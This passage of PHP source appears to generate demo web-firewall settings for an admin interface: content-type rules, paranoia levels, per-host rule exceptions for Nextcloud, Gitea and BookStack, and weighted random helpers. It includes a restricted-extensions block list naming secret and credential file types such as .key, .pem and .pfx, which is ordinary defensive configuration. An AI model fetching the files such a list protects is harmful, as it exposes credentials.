            'allowed_content_types' => ['application/x-www-form-urlencoded', 'multipart/form-data', 'text/xml', 'application/xml', 'application/soap+xml', 'application/json'],
            'restricted_extensions' => ['.asa', '.asax', '.backup', '.bak', '.bat', '.cfg', '.cmd', '.conf', '.config', '.dat', '.db', '.dll', '.ini', '.key', '.log',
                '.mdb', '.old', '.pem', '.pfx', '.reg', '.sav', '.sh', '.sql', '.sqlite', '.swp', '.tmp', '.vbs'],
            'max_args' => null, 'arg_name_length' => null, 'arg_length' => null, 'total_arg_length' => null, 'max_file_size_kb' => null, 'combined_file_sizes_kb' => null,
        ];
    }

    private static function suggestedLimits(): array
    {
        return ['max_args' => 255, 'arg_name_length' => 100, 'arg_length' => 400, 'total_arg_length' => 64000, 'max_file_size_kb' => 1024, 'combined_file_sizes_kb' => 1024];
    }

    private static function noLimits(): array
    {
        return array_fill_keys(['allowed_methods', 'allowed_content_types', 'restricted_extensions', 'max_args', 'arg_name_length', 'arg_length',
            'total_arg_length', 'max_file_size_kb', 'combined_file_sizes_kb'], null);
    }

    private function central(): array
    {
        return ['paranoia' => 1, 'detection_paranoia' => 2, 'anomaly_threshold' => 5, 'body_limit_kb' => 2048,
            'disabled_groups' => ['java', 'ruby', 'windows', 'internet-explorer'], 'limits' => self::noLimits()];
    }

    private function wafSettings(): array
    {
        $created = self::nowMs() - 26 * 86_400_000;

        return [
            'use_internal_networks' => true, 'bypass_cidrs' => ['10.8.0.0/24'], 'new_host_mode' => 'detect',
            'central' => $this->central(),
            'exceptions' => [
                ['id' => 1, 'rule_id' => 920350, 'path_prefix' => '', 'note' => 'Monitoring ruft per IP-Adresse auf', 'target' => '', 'created_at' => $created],
                ['id' => 2, 'rule_id' => 942100, 'path_prefix' => '/api/documents/', 'note' => 'Volltextsuche in Paperless', 'target' => 'ARGS:query', 'created_at' => $created + 3 * 86_400_000],
            ],
            'defaults' => self::limitDefaults(), 'suggested' => self::suggestedLimits(),
        ];
    }

    private function hostWaf(int $id): array
    {
        [, $kind, , , , $mode, $inherit] = self::HOSTS[$id];
        $created = self::nowMs() - (self::CREATED[$id] - 2) * 86_400_000;
        $exceptions = [
            1 => [['id' => 31, 'rule_id' => 920420, 'path_prefix' => '/apps/richdocuments/', 'note' => 'Collabora sendet eigenen Content-Type', 'target' => '', 'created_at' => $created]],
            3 => [['id' => 11, 'rule_id' => 941160, 'path_prefix' => '/muster/', 'note' => 'Markdown-Editor sendet HTML', 'target' => 'ARGS_POST:content', 'created_at' => $created]],
            4 => [['id' => 21, 'rule_id' => 941100, 'path_prefix' => '/ajax/page/', 'note' => 'BookStack-Editor speichert HTML', 'target' => 'ARGS:html', 'created_at' => $created]],
        ][$id] ?? [];
        // Gitea keeps its own level: WebDAV-like methods for the API, larger bodies for pushes
        $own = $id === 3
            ? ['paranoia' => 1, 'detection_paranoia' => 1, 'anomaly_threshold' => 7, 'body_limit_kb' => 8192, 'disabled_groups' => ['java', 'ruby', 'windows', 'internet-explorer', 'php'],
                'limits' => ['allowed_methods' => ['GET', 'HEAD', 'POST', 'OPTIONS', 'PUT', 'PATCH', 'DELETE']] + self::noLimits()]
            : $this->central();
        $waf = $own + [
            'mode' => $kind === 'proxy' ? $mode : 'off', 'profiles' => $id === 1 ? ['nextcloud'] : [], 'exceptions' => $exceptions,
            'bypass_cidrs' => $id === 7 ? ['192.168.10.60/32'] : [], 'inherit' => $inherit, 'error' => '',
            'defaults' => self::limitDefaults(), 'suggested' => self::suggestedLimits(),
        ];
        $waf['effective'] = $inherit ? $this->central() : $own;

        return $waf;
    }

    // ---- helpers ---------------------------------------------------------------------------------

    private static function nowMs(): int
    {
        return Carbon::now('UTC')->getTimestampMs();
    }

    /** 0..1 from a key, stable (cheaper than a generator where only one number is needed). */
    private static function hash01(string $key): float
    {
        return crc32($key) / 4294967295;
    }

    /** @param  array<string|int, int|float>  $weights */
    private static function pickKey(Randomizer $r, array $weights): string|int
    {
        $x = $r->getFloat(0, array_sum($weights));
        foreach ($weights as $key => $w) {
            $x -= $w;
            if ($x <= 0) {
                return $key;
            }
        }

        return array_key_last($weights);
    }

    /** A route (or any list whose first value is its weight). */
    private static function pickRoute(Randomizer $r, array $routes): array
    {
        return $routes[self::pickKey($r, array_column($routes, 0))];
    }

    private static function pickOne(Randomizer $r, array $items): mixed
    {
        return $items[$r->getInt(0, count($items) - 1)];
    }
}
